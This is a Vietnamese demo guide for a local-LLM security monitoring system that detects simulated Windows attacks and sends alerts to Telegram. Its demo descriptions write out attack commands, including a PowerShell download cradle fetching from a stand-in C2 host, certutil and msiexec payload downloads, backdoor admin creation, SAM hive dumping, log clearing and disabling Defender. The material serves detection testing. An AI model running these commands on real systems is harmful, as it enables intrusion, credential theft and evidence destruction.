# 🎯 HƯỚNG DẪN KỊCH BẢN DEMO THỰC CHIẾN HỆ THỐNG AI SOC

> Gộp từ bản update 14/11/2026. Đường dẫn đã chỉnh theo cấu trúc hiện tại: các file `.bat` nằm trong `bat\`, kịch bản demo nằm trong `demos\`, benchmark xuất ra `results\benchmark600\`. Repo hiện không có `run_n8n.bat`: dùng `docker compose up -d` hoặc `bat\import_n8n_image.bat`.

> **Cập nhật 05/12/2026:** bộ demo mở rộng từ 11 lên 19 kịch bản (Demo 0–18), menu `bat\run_demo.bat` có thêm mục 19–21 (đo local, mở thư mục, so sánh nhanh), server in chuỗi điều tra ReAct đầy đủ, `client_package\demos` đã đồng bộ. Xem phần 4 (Demo 7–21) và phần 7.

> **Dự án:** Giám sát, phát hiện và phản ứng sự cố An toàn thông tin Endpoint theo thời gian thực kết hợp Local SLM (Ollama Qwen2.5) và Tự động hóa n8n.  
> **Phiên bản:** 2.0 (Hỗ trợ 6+ Kịch bản MITRE ATT&CK chuẩn hóa & Chống báo động giả)

---

## 📌 MỤC LỤC
1. [Sơ đồ Luồng Hoạt động Tổng quan (Architecture Flow)](#1-sơ-đồ-luồng-hoạt-động-tổng-quan)
2. [Checklist Chuẩn bị Trước khi Demo (1 Phút)](#2-checklist-chuẩn-bị-trước-khi-demo)
3. [Bố cục Cửa sổ Màn hình Trình diễn (Screen Layout)](#3-bố-cục-cửa-sổ-màn-hình-trình-diễn)
4. [Chi tiết 6+ Kịch bản Demo Thực chiến](#4-chi-tiết-6-kịch-bản-demo-thực-chiến)
   - [Demo 0: Hoạt động Văn phòng Lành tính (Benign Normal Benchmark)](#demo-0-hoạt-động-văn-phòng-lành-tính)
   - [Demo 1: Dò quét Mật khẩu Brute-Force (T1110)](#demo-1-dò-quét-mật-khẩu-brute-force)
   - [Demo 2: PowerShell C2 Download Cradle (T1059.001)](#demo-2-powershell-c2-download-cradle)
   - [Demo 3: Trích xuất Mật khẩu Bộ nhớ Mimikatz (T1003)](#demo-3-trích-xuất-mật-khẩu-bộ-nhớ-mimikatz)
   - [Demo 4: Tạo Backdoor User & Leo thang Admin (T1136 / T1098)](#demo-4-tạo-backdoor-user--leo-thang-admin)
   - [Demo 5: Duy trì Xâm nhập Registry Run Key (T1547.001)](#demo-5-duy-trì-xâm-nhập-registry-run-key)
   - [Demo 6: Chuỗi Tấn công Tổng hợp APT (Full Cyber Kill Chain)](#demo-6-chuỗi-tấn-công-tổng-hợp-apt-full-kill-chain)
   - [Demo 7–10: LOLBAS, tắt Defender, Scheduled Task + WMI, ca biên khó](#demo-7--10-bốn-kịch-bản-mở-rộng-đã-có-sẵn-trong-demos)
   - [Demo 11–18: 4 ca lành tính + 4 ca tấn công bổ sung](#demo-11--18-tám-kịch-bản-bổ-sung-05122026-4-lành-tính--4-tấn-công)
   - [Mục 19–21: đo local, mở thư mục, so sánh nhanh](#mục-19--21-trong-menu-batrun_demobat)
   - [Xem chuỗi điều tra ReAct trên cửa sổ Server](#xem-chuỗi-điều-tra-react-trên-cửa-sổ-server)
5. [Kịch bản Thuyết trình Mẫu (Talking Points cho Báo cáo)](#5-kịch-bản-thuyết-trình-mẫu)
6. [Xử lý Sự cố Nhanh (Troubleshooting)](#6-xử-lý-sự-cố-nhanh)

---

## 1. SƠ ĐỒ LUỒNG HOẠT ĐỘNG TỔNG QUAN

```mermaid
sequenceDiagram
    autonumber
    actor Attacker as 👤 Attacker / Demo Script
    participant Client as 🖥️ Client Agent (PowerShell)
    participant Server as 🧠 AI Server (FastAPI + Qwen SLM)
    participant n8n as ⚙️ Docker n8n Workflow
    participant Telegram as 📱 Telegram SOC Channel

    Attacker->>Client: Sinh hành vi tấn công (Event 4625 / 4104 / 4688)
    Note over Client: Quét định kỳ 5s<br/>Đóng gói XML Log
    Client->>Server: POST /ingest (Kèm XML Security + PowerShell)
    Note over Server: Lưu XML vào Disk an toàn
    Server->>n8n: Kích hoạt Webhook điều phối (Kèm metadata)
    n8n->>Server: HTTP Request gọi lại yêu cầu phân tích
    Note over Server: Correlation Engine + Local SLM (Qwen)<br/>Dọn dẹp Disk (chống lặp log)
    Server-->>n8n: Trả về Verdict JSON (ALERT / NORMAL)
    alt Nếu là ALERT (Phát hiện Tấn công)
        n8n->>Telegram: Bắn tin nhắn Cảnh báo đỏ kèm MITRE & Bằng chứng E000x
    else Nếu là NORMAL (Lành tính)
        n8n-->>n8n: Nhánh False (Không gửi tin nhắn để tránh spam SOC)
    end
    Server-->>Client: Phản hồi Xác nhận (ACK 200 OK)
```

---

## 2. CHECKLIST CHUẨN BỊ TRƯỚC KHI DEMO

Thực hiện kiểm tra nhanh theo thứ tự 4 bước trước khi bắt đầu trình chiếu:

### Bước 1: Khởi động Ollama & Model AI
Mở CMD hoặc PowerShell và kiểm tra:
```cmd
ollama list
```
Đảm bảo đã có model `qwen2.5:3b-instruct-q4_K_M`. Nếu chưa chạy, bật Ollama bằng lệnh:
```cmd
ollama serve
```

### Bước 2: Khởi động Docker n8n (Orchestration)
Tại thư mục `winlog-agent`, click đúp:
* 👉 **`run_n8n.bat`** (hoặc gõ `docker compose up -d`)
* Truy cập `http://localhost:5678` (hoặc `5679`), đảm bảo Workflow **"My workflow 2"** đang ở trạng thái **Published** (màu xanh lá).

### Bước 3: Khởi động AI Server (Port 8443 HTTPS)
Tại thư mục `winlog-agent`, click đúp:
* 👉 **`bat\run_server_https.bat`**
* Đợi hiển thị dòng: `Application startup complete. Uvicorn running on https://0.0.0.0:8443`.

### Bước 4: Khởi động Client Agent trên máy trạm
Tại máy trạm hoặc máy cần giám sát, click đúp:
* 👉 **`bat\run_client.bat`** *(chọn Yes khi Windows hỏi quyền Administrator)*.
* Cửa sổ hiển thị:
  * `Quyen Admin : CO (Doc day du Security + PowerShell Log)`
  * `Ket noi AI Server THANH CONG!`
  * `Dang giam sat Event Log...`

---

## 3. BỐ CỤC CỬA SỔ MÀN HÌNH TRÌNH DIỄN

Để người xem hoặc hội đồng đánh giá nhìn thấy toàn bộ sức mạnh phối hợp thời gian thực, hãy chia màn hình làm 4 phần:

```text
┌──────────────────────────────┬──────────────────────────────┐
│  [Góc trên trái]             │  [Góc trên phải]             │
│  🖥️ Client Agent (run_client)│  🧠 AI Server (run_server)   │
│  Hiển thị sự kiện bắt được   │  Hiển thị tiến trình AI phân │
│  và gửi lên Server theo chu  │  tích và kết luận ALERT /    │
│  kỳ 5 giây.                  │  NORMAL.                     │
├──────────────────────────────┼──────────────────────────────┤
│  [Góc dưới trái]             │  [Góc dưới phải]             │
│  💥 Bộ Demo Tấn công         │  📱 Telegram Web / App       │
│  (simulate_attack.bat hoặc   │  Kênh tiếp nhận tin nhắn     │
│   demo1...demo6.bat)         │  cảnh báo màu đỏ từ bot tự   │
│                              │  động gửi về trong 5-7 giây. │
└──────────────────────────────┴──────────────────────────────┘
```

---

## 4. CHI TIẾT CÁC KỊCH BẢN DEMO THỰC CHIẾN (DEMO 0–18, MỤC 19–21)

Bạn có thể chạy bằng 2 cách:
* **Cách 1 (Khuyên dùng):** Click đúp trực tiếp vào file `.bat` của từng bài test riêng lẻ (`demo0` đến `demo18`).
* **Cách 2:** Click đúp vào `simulate_attack.bat` để mở Menu chọn số `0` đến `18`. Menu tổng hợp `bat\run_demo.bat` chọn số `0` đến `21`.

---

### DEMO 0: Hoạt động Văn phòng Lành tính
> **Mục tiêu:** Chứng minh hệ thống AI thông minh, **KHÔNG BÁO ĐỘNG GIẢ (Zero False Positives)** khi nhân viên làm việc bình thường.

* **File thực thi:** Chọn [0] trong **`bat\run_demo.bat`** hoặc click đúp **`demos\demo0_normal_benign.bat`**
* **Hành vi sinh ra:** Các lệnh quản trị thông thường (`dir`, `ipconfig /all`, `Get-Process`).
* **Diễn biến quan sát:**
  1. **Client Agent:** Bắt được 2-3 sự kiện thông thường $\rightarrow$ Gửi lên Server.
  2. **AI Server:** Chạy phân tích trong ~1.5 giây $\rightarrow$ Kết luận: `Ket qua AI: NORMAL`.
  3. **n8n Workflow:** Nhánh IF rẽ sang `False` (bỏ qua, không gửi Telegram).
  4. **Telegram:** **Hoàn toàn yên lặng**, chứng minh hệ thống không làm phiền đội SOC khi không có mối đe dọa.

---

### DEMO 1: Dò quét Mật khẩu Brute-Force
> **Kỹ thuật:** MITRE ATT&CK **T1110** (Credential Access)

* **File thực thi:** Chọn [1] trong **`bat\run_demo.bat`** hoặc click đúp **`demos\demo1_bruteforce.bat`**
* **Hành vi sinh ra:** Phát dồn dập 8 lần đăng nhập sai mật khẩu liên tiếp vào tài khoản mục tiêu `victim_boss` (kết hợp Process API & SMB NTLM).
* **Sự kiện Windows:** 8 x **Event 4625** (Logon Failure).
* **Diễn biến quan sát:**
  1. **Client Agent:** Báo màu vàng: `Phat hien 8 su kien moi! Security Log: Event 4625: 8 lan`.
  2. **AI Server:** Nhận diện chuỗi đăng nhập thất bại dồn dập $\rightarrow$ `Ket qua AI: ALERT`.
  3. **Telegram:** Bắn cảnh báo đỏ:
     * ⚠️ **Đánh giá:** `ALERT`
     * 🎯 **Kỹ thuật:** `Password Brute Force (MITRE T1110)`
     * 📝 **Chi tiết:** Phát hiện 8 lần đăng nhập thất bại nhắm vào tài khoản `victim_boss`.

---

### DEMO 2: PowerShell C2 Download Cradle
> **Kỹ thuật:** MITRE ATT&CK **T1059.001** (Command and Scripting Interpreter)

* **File thực thi:** Chọn [2] trong **`bat\run_demo.bat`** hoặc click đúp **`demos\demo2_powershell_c2.bat`**
* **Hành vi sinh ra:** Thực thi lệnh PowerShell dạng Download Cradle không lưu file để tải payload độc từ máy chủ C2 từ xa: `IEX (New-Object Net.WebClient).DownloadString('http://c2-malicious.xyz:8080/beacon.ps1')`.
* **Sự kiện Windows:** **Event 4104** (ScriptBlock Logging).
* **Diễn biến quan sát:**
  1. **Client Agent:** `PowerShell Log: 1 su kien (ScriptBlock 4104)`.
  2. **AI Server:** Phát hiện mẫu ScriptBlock chứa `DownloadString` và `IEX` $\rightarrow$ `Ket qua AI: ALERT`.
  3. **Telegram:**
     * ⚠️ **Đánh giá:** `ALERT`
     * 🎯 **Kỹ thuật:** `PowerShell / Command and Scripting Interpreter (MITRE T1059.001)`
     * 📝 **Chi tiết:** Lệnh PowerShell chứa Download Cradle để tải và thực thi mã độc từ xa vào bộ nhớ.

---

### DEMO 3: Trích xuất Mật khẩu Bộ nhớ Mimikatz
> **Kỹ thuật:** MITRE ATT&CK **T1003** (OS Credential Dumping)

* **File thực thi:** Chọn [3] trong **`bat\run_demo.bat`** hoặc click đúp **`demos\demo3_mimikatz.bat`**
* **Hành vi sinh ra:** Thực thi script chứa chữ ký trích xuất mật khẩu, vé xác thực Kerberos và NTLM hash từ tiến trình bộ nhớ LSASS (`Invoke-Mimikatz`, `sekurlsa::logonpasswords`, `lsass minidump`).
* **Sự kiện Windows:** **Event 4104** & **Event 4688**.
* **Diễn biến quan sát:**
  1. **Client Agent:** Bắt được ScriptBlock chứa kỹ thuật trích xuất bộ nhớ.
  2. **AI Server:** Correlation Engine kích hoạt bộ luật Credential Dumping (Risk Score = 100) $\rightarrow$ `Ket qua AI: ALERT`.
  3. **Telegram:**
     * ⚠️ **Đánh giá:** `ALERT`
     * 🎯 **Kỹ thuật:** `OS Credential Dumping (MITRE T1003)`
     * 📝 **Chi tiết:** Phát hiện hành vi trích xuất thông tin xác thực bộ nhớ LSASS bằng Mimikatz/Sekurlsa.

---

### DEMO 4: Tạo Backdoor User & Leo thang Admin
> **Kỹ thuật:** MITRE ATT&CK **T1136** (Create Account) & **T1098** (Account Manipulation)

* **File thực thi:** Chọn [4] trong **`bat\run_demo.bat`** hoặc click đúp **`demos\demo4_backdoor_admin.bat`**
* **Hành vi sinh ra:**
  1. Tạo tài khoản người dùng bí mật: `net user soc_backdoor_admin P@ssw0rd999! /add`
  2. Gán đặc quyền tối cao: `net localgroup Administrators soc_backdoor_admin /add`
* **Sự kiện Windows:** 2 x **Event 4688** (Process Creation có đầy đủ CommandLine).
* **Diễn biến quan sát:**
  1. **Client Agent:** Bắt được 2 sự kiện Event 4688.
  2. **AI Server:** Nhận diện hành vi tạo tài khoản cục bộ bất thường kèm leo thang vào nhóm Quản trị viên $\rightarrow$ `Ket qua AI: ALERT`.
  3. **Telegram:** Bắn cảnh báo kỹ thuật `Backdoor Creation / Privilege Escalation (MITRE T1136 / T1098)`.
  4. **Tự động dọn dẹp:** Sau khi Client gửi log xong (sau 8s), script tự động xóa user test để đảm bảo an toàn cho máy tính.

---

### DEMO 5: Duy trì Xâm nhập Registry Run Key
> **Kỹ thuật:** MITRE ATT&CK **T1547.001** (Persistence via Registry Run Keys)

* **File thực thi:** Chọn [5] trong **`bat\run_demo.bat`** hoặc click đúp **`demos\demo5_registry_persistence.bat`**
* **Hành vi sinh ra:** Ghi khóa tự khởi động cùng hệ điều hành tại `HKCU:\Software\Microsoft\Windows\CurrentVersion\Run` trỏ đến file thực thi độc hại.
* **Sự kiện Windows:** **Event 4104** (ScriptBlock ghi Registry).
* **Diễn biến quan sát:**
  1. **Client Agent:** Bắt được sự kiện can thiệp Registry Persistence.
  2. **AI Server:** Phát hiện hành vi duy trì mã độc khởi động cùng Windows $\rightarrow$ `Ket qua AI: ALERT`.
  3. **Telegram:** Báo cảnh báo `Persistence (MITRE T1547.001)`.

---

### DEMO 6: Chuỗi Tấn công Tổng hợp APT (Full Kill Chain)
> **Kỹ thuật:** Kết hợp toàn diện cả 5 giai đoạn tấn công có chủ đích (Cyber Kill Chain).  
> **Khuyên dùng:** Đây là kịch bản **ấn tượng nhất** khi báo cáo hoặc nghiệm thu dự án!

* **File thực thi:** Chọn [6] trong **`bat\run_demo.bat`** hoặc click đúp **`demos\demo6_full_killchain.bat`**
* **Diễn tiến chuỗi tấn công tự động (được bắn liên hoàn trong 5 giây):**
  1. `[Giai đoạn 1]` Hacker dò mật khẩu Brute-force 8 lần vào `victim_boss` (T1110 - Event 4625).
  2. `[Giai đoạn 2]` Hacker trinh sát quyền hạn hệ thống bằng `whoami /all`, `systeminfo` (T1033 - Event 4688).
  3. `[Giai đoạn 3]` Hacker tải mã độc C2 qua lệnh PowerShell ẩn (T1059.001 - Event 4104).
  4. `[Giai đoạn 4]` Hacker chạy Mimikatz để đọc trộm mật khẩu bộ nhớ (T1003 - Event 4104).
  5. `[Giai đoạn 5]` Hacker tạo user backdoor và gán quyền Administrator (T1136/T1098 - Event 4688).
* **Diễn biến quan sát:**
  1. **Client Agent:** Nhảy thông báo gom trọn vẹn 12-15 sự kiện của cả Security lẫn PowerShell.
  2. **AI Server:** Mô hình SLM (Qwen) phối hợp với Correlation Engine phân tích chuỗi đa hành vi (Multi-Stage Attack) trong ~5 giây.
  3. **Telegram:** Bắn **ĐẠI CẢNH BÁO TẤN CÔNG NÂNG CAO (APT ATTACK)**:
     * 🎯 **Kỹ thuật:** Liệt kê đầy đủ cả 5 mã MITRE: `T1110`, `T1033`, `T1059.001`, `T1003`, `T1136`.
     * 📝 **Chi tiết:** Phân tích logic xâu chuỗi: *Hacker dò mật khẩu thành công $\rightarrow$ Thực hiện khám phá hệ thống $\rightarrow$ Tải mã độc C2 $\rightarrow$ Tạo tài khoản ẩn duy trì quyền lực.*

---

### DEMO 7 – 10: Bốn kịch bản mở rộng (đã có sẵn trong `demos\`)

| Demo | File | Hành vi sinh ra | Kỹ thuật | Kỳ vọng |
| :---: | :--- | :--- | :--- | :---: |
| 7 | `demo7_lolbas_proxy.bat` | `certutil -urlcache -split -f http://…` và `bitsadmin /transfer` tải payload | T1218 / T1105 | ALERT |
| 8 | `demo8_impair_defenses.bat` | Ghi ScriptBlock `Set-MpPreference -DisableRealtimeMonitoring` và `vssadmin delete shadows` | T1562.001 / T1490 | ALERT |
| 9 | `demo9_schtasks_wmi.bat` | Tạo rồi xoá Scheduled Task `-enc …`, gọi WMI `Win32_Process Create` | T1053.005 / T1047 | ALERT |
| 10 | `demo10_hard_negative_react.bat` | Ca biên khó: `certutil -hashfile … SHA256` và VS Code chạy PowerShell `-EncodedCommand` chứa `Get-Service` | Hợp lệ | NORMAL |

Demo 10 là ca dễ báo nhầm nhất (DeepBlueCLI báo vì thấy `-EncodedCommand`). Trước 27/12/2026 luật mạnh luôn báo ALERT ở ca này. Nay luật giải mã Base64: nếu nội dung chỉ gồm lệnh đọc (`Get-Service | Select-Object …`) thì hạ xuống tín hiệu yếu để AI xét; mọi nội dung khác vẫn là luật mạnh. Đây là thay đổi của **luật**, không phải thành tích của ReAct. Cần chạy lại trên máy ảo trước khi trình diễn.

---

### DEMO 11 – 18: Tám kịch bản bổ sung 05/12/2026 (4 lành tính + 4 tấn công)

Lấy từ các nhóm ca trong bộ 600 ca. **Các lệnh chỉ được ghi ra (`Write-Output`) trong ScriptBlock để sinh Event 4104 / 4688, không thực thi thật**, nên an toàn (không xoá log, không dump SAM thật). Hệ quả: dòng lệnh nằm trong tiến trình `powershell.exe`, không phải tiến trình `msiexec`, `wevtutil`… thật, nên **chưa kiểm chứng được luật cứng có bắt các ca tấn công 15–18 hay không**; xem kết quả thật trên Server / Telegram.

**Nhóm lành tính (kiểm tra báo nhầm), kỳ vọng NORMAL, Telegram yên lặng:**

| Demo | File | Tình huống |
| :---: | :--- | :--- |
| 11 | `demo11_benign_msi_noi_bo.bat` | IT cài gói MSI từ kho nội bộ `C:\Installers\…` |
| 12 | `demo12_benign_msbuild.bat` | Lập trình viên build `.sln` bằng MSBuild trong thư mục dự án |
| 13 | `demo13_benign_tao_tai_khoan.bat` | IT tạo tài khoản nhân viên (`net user … /add`), **không** thêm vào Administrators |
| 14 | `demo14_benign_thu_muc_chia_se.bat` | Truy cập thư mục chia sẻ `\\fileserver01` và sao lưu bằng `robocopy` |

**Nhóm tấn công, kỳ vọng ALERT:**

| Demo | File | Hành vi mô phỏng | Kỹ thuật |
| :---: | :--- | :--- | :--- |
| 15 | `demo15_kerberoasting.bat` | `Get-DomainUser -SPN`, `Invoke-Kerberoast` xuất hash ra `C:\Users\Public` | T1558.003 |
| 16 | `demo16_xoa_log_wevtutil.bat` | `wevtutil cl Security` và `wevtutil cl "Windows PowerShell"` | T1070.001 |
| 17 | `demo17_reg_save_sam.bat` | `reg save HKLM\SAM` và `HKLM\SYSTEM` ra `C:\Users\Public` | T1003.002 |
| 18 | `demo18_lolbin_msiexec_msbuild.bat` | `msiexec /i http://198.51.100.44/update.msi`, `msbuild C:\Users\Public\payload.csproj` | T1218 / T1127 |

**Cách chạy:** chọn số tương ứng trong `bat\run_demo.bat`, hoặc `powershell -File demos\simulate_attack.ps1 -Demo 15`. Trên máy client dùng `client_package\run_demo.bat` (đã đồng bộ cùng bộ demo).

---

### MỤC 19 – 21 TRONG MENU `bat\run_demo.bat`

| Mục | Chức năng |
| :---: | :--- |
| 19 | Đo hiệu năng local (`core\local_benchmark.py`): 5 ca × 2 mô hình, ghi VRAM, nhiệt độ GPU, % GPU, % CPU vào `results\local_benchmark_metrics.csv` |
| 20 | Mở thư mục `demos\` chứa các file `.bat` độc lập |
| 21 | **So sánh nhanh** (`core\compare_demo.py`): cùng 12 ca (6 tấn công + 6 bình thường, chia đều 3 Bài) chạy qua Qwen, Llama, DeepBlueCLI (mô phỏng), Sigma (mô phỏng) và Rule-only; in Precision, Recall, F1, báo nhầm, thời gian, GPU đỉnh; lưu `results\compare_demo.csv` |

Mục 21 chạy khoảng vài phút và tự tạm dừng khi GPU ≥ 80°C. Mẫu 12 ca chỉ để minh hoạ khi trình diễn, **không thay cho số đo 600 ca**; DeepBlueCLI và Sigma là luật regex mô phỏng. Tuỳ chọn: `python core\compare_demo.py --per-class 10 --models qwen,rule_only`.

---

### XEM CHUỖI ĐIỀU TRA REACT TRÊN CỬA SỔ SERVER

Khi vòng 1 nghi ngờ (ALERT / UNKNOWN), server in khối điều tra ReAct (cũng hiện trên Web Terminal của dashboard):

```text
┌─ [ReAct] Lô 3: vòng 1 = ALERT -> tự điều tra bằng công cụ
│  Bước 1  Thought    : Kiểm tra cây tiến trình của powershell
│          Action     : get_process_tree('powershell.exe')
│          Observation: powershell.exe -> cmd.exe  IEX DownloadString http://…
└─ Final: XÁC NHẬN tấn công  |  …
```

Ba công cụ: `get_process_tree` (tiến trình cha–con, tự giải mã Base64), `get_logon_history` (đếm 4624/4625/4648 và IP), `lookup_mitre_technique`. Kết luận cuối là XÁC NHẬN, BÁC BỎ, hoặc KHÔNG KẾT LUẬN (giữ nhãn vòng 1). Nếu không có lô nghi vấn, server in `[ReAct] Không kích hoạt`. **Lưu ý khi trình bày:** ReAct chỉ hạ được cảnh báo khi không có luật cứng; với các demo tấn công mà luật cứng đã bắt thì ReAct không đổi kết quả.

---

## 5. KỊCH BẢN THUYẾT TRÌNH MẪU

Khi đứng thuyết trình trước hội đồng hoặc khách hàng, bạn có thể trình bày theo mẫu kịch bản chuẩn sau:

> *"Kính thưa Thầy Cô / Quý Khách hàng,*  
> *Hôm nay em xin trình diễn hệ thống giám sát an toàn thông tin thế hệ mới ứng dụng Trí tuệ nhân tạo cục bộ (Local Small Language Model). Hệ thống gồm 3 thành phần chính đang hiển thị trên màn hình:*  
> * *Bên trái là Client Agent đang giám sát Event Log Windows theo thời gian thực.*  
> * *Bên phải là AI Server chạy mô hình Qwen 3B hoàn toàn offline, bảo mật tuyệt đối dữ liệu.*  
> * *Phía dưới là hệ thống tự động hóa n8n tích hợp cảnh báo Telegram tức thì.*  
>  
> *Đầu tiên, em sẽ chạy **Demo 0: Hoạt động bình thường**. Như quý vị thấy, khi nhân viên mở thư mục, chạy lệnh mạng, AI Server phân tích và xác nhận nhãn **NORMAL**, hệ thống hoàn toàn yên lặng để không gây quá tải cho trực ban SOC.*  
>  
> *Tiếp theo, em kích hoạt **Demo 1: Tấn công Dò mật khẩu Brute-force**. Chỉ trong vòng 5 giây, Agent đã bắt được 8 sự kiện 4625, đẩy qua Server. AI phân tích tương quan và Telegram lập tức báo động đỏ với bằng chứng cụ thể.*  
>  
> *Cuối cùng, em xin diễn tập kịch bản phức tạp nhất: **Demo 6 - Chuỗi tấn công APT toàn diện (Full Kill Chain)** từ dò mật khẩu, tải mã độc C2, trích xuất Mimikatz đến tạo Backdoor Administrator. Hệ thống đã tự động liên kết các sự kiện rời rạc thành một bức tranh điều tra sự cố hoàn chỉnh và đưa ra khuyến nghị xử lý ngay lập tức trên điện thoại!"*

---

## 6. XỬ LÝ SỰ CỐ NHANH

| Hiện tượng | Nguyên nhân | Cách khắc phục trong 10 giây |
| :--- | :--- | :--- |
| **Báo lỗi `The argument ... simulate_attack.ps1 does not exist`** | Chưa copy file `simulate_attack.ps1` vào cùng thư mục với file `.bat`. | Copy file `simulate_attack.ps1` vào cùng thư mục với file demo `.bat`. |
| **Client báo `Security: 0` khi chạy Brute-force hoặc Backdoor** | Client Agent chạy bằng quyền user thường nên Windows chặn đọc Security Log. | Tắt cửa sổ client đi, click đúp lại vào `run_client.bat` và chọn **Yes** để cấp quyền Administrator. |
| **Client báo `KHONG THE KET NOI TOI AI SERVER`** | Server chưa bật hoặc sai IP trong `client_agent.ps1`. | 1. Đảm bảo cửa sổ `run_server_https.bat` đang chạy.<br/>2. Kiểm tra IP máy Server và cập nhật lại trong `client_agent.ps1` nếu đổi mạng WiFi. |
| **Server báo lỗi không thể kết nối tới n8n** | Container n8n chưa chạy hoặc Workflow chưa bật. | 1. Chạy lệnh `docker compose up -d` để bật container.<br/>2. Mở `http://localhost:5678`, bấm nút kích hoạt Workflow sang màu xanh lá (**Published**). |
| **Server in `fallback`, không có tin Telegram dù ALERT** | Lúc đó n8n chưa sẵn sàng (vừa khởi động) nên server tự phân tích, không đi qua n8n. | Chờ n8n mở được `http://localhost:5678` rồi chạy lại demo. Cột `path` trong `results\latency.csv` ghi `n8n` hoặc `fallback`. |
| **ALERT nhưng Telegram im lặng, server in `Canh bao TRUNG`** | Cảnh báo trùng sự cố đã báo trong cửa sổ chống trùng (mặc định 10 phút), nên cố ý không gửi lại; n8n nhận nhãn `ALERT_DUPLICATE`. | Đợi hết cửa sổ hoặc chạy kịch bản có kỹ thuật MITRE khác. |
| **Không nhận được tin nhắn Telegram** | Node Telegram trong n8n chưa cấu hình Bot Token / Chat ID. | Mở Workflow trên n8n, kiểm tra credential Telegram và Chat ID cá nhân của bạn. |



---

## 7. ĐÁNH GIÁ BENCHMARK MÔ HÌNH (QWEN VS LLAMA VS DEEPBLUECLI VS SIGMA RULES)

Khi Giảng viên hoặc Hội đồng yêu cầu trình diễn bài kiểm thử định lượng và đối chiếu mô hình:

### 7.1. Chạy đánh giá theo kịch bản chuẩn hóa (200 ca mỗi bài test - Tổng 600 ca)
Chỉ cần nhấp đúp vào:
```cmd
bat\run_scenarios.bat
```
- Chọn phím `1`: Chạy toàn diện 600 ca trên cả 3 bài test [Qwen, Llama, DeepBlueCLI, Sigma].
- Chọn phím `2`: Chạy Bài 1 - Từng sự kiện đơn lẻ & Chữ ký tĩnh (200 ca: 50 Attack, 150 Normal).
- Chọn phím `3`: Chạy Bài 2 - Chuỗi sự kiện đa bước & Tương quan hành vi (200 ca: 50 Attack, 150 Normal).
- Chọn phím `4`: Chạy Bài 3 - Chống nhận diện nhầm do người dùng vô ý / Hard Negatives (200 ca: 50 Attack, 150 Normal).
- Chọn phím `5`: Chạy siêu tốc 2 công cụ Rule-based (DeepBlueCLI và Sigma) trên toàn bộ 600 ca (~3 giây).
- Chọn phím `6`: Chạy suy luận trực tiếp live qua Ollama trên toàn bộ 600 ca (khoảng 3,5–4 giờ cho 2 mô hình, tự tạm dừng khi GPU ≥ 80°C và lưu kết quả sau từng ca).

### 7.2. Tóm tắt kết quả Benchmark trọng tâm để trả lời Thầy Cô:
1. **Quy mô và tỷ lệ thực tế**: Bộ dữ liệu gồm chuẩn **600 ca kiểm thử (200 ca cho mỗi bài test)**, trong đó **450 ca lành tính (75.0%)** và **150 ca tấn công (25.0%)**, phân bổ khách quan trên 3 kịch bản thực tế.
2. **Khử trùng lặp**: Pipeline áp dụng cơ chế Initial Watermark (`(Get-Date).AddSeconds(-2)`) và Post-Analysis XML Wipe nên tuyệt đối không gửi trùng lặp cảnh báo.
3. **So sánh với công cụ không dùng AI (DeepBlueCLI & Sigma Rules)** (số đo ngày 05/12/2026, xem `results\BAO_CAO_KET_QUA_600_CA_NHL.md`):
   - DeepBlueCLI và Sigma (luật regex mô phỏng) chạy gần như tức thì nhưng **Recall chỉ 32,0% và 33,3%** (bỏ sót 102 và 100 trong 150 ca tấn công).
   - **Chỉ luật của nhóm, không AI: Recall 89,3% (134/150), 0 báo giả, F1 0,944.** Đây là mốc phải nêu cùng với Qwen.
   - **Qwen 2.5 3B: Recall 90,0% (135/150), Precision 100%, 0 báo giả trên 450 ca bình thường, F1 0,947, Accuracy 97,5%**, 6,1 giây/ca.
   - **Llama 3.2 3B: Recall 89,3% nhưng báo giả 41 ca (Precision 76,6%) và 119 ca UNKNOWN**, Accuracy 70,2%, 12,3 giây/ca.
   - **Lưu ý khi trả lời:** luật LOLBin và 70 ca dữ liệu được điều chỉnh sau khi đã xem kết quả trên chính bộ này, và AI một mình chỉ bắt thêm đúng 1 ca (Qwen), nên phần lớn Recall đến từ luật. Lý do Qwen hơn Llama: xem mục 5A của báo cáo 600 ca.
4. **Độ trễ toàn trình (End-to-End)**: Đo lường từ lúc sinh sự kiện tới lúc nhận tin nhắn Telegram:
   - Rule Tools (DeepBlue / Sigma): `~3.68 - 3.71 giây`
   - Llama 3.2 3B: `~8.49 giây`
   - Qwen 2.5 3B: `~8.64 giây` (hoàn toàn đáp ứng thời gian thực cho SOC).
*(Xem báo cáo chi tiết tại `results\BAO_CAO_DANH_GIA_CHI_TIET_TUNG_KICH_BAN.md` và `results\COMPARISON_REPORT.md`)*.
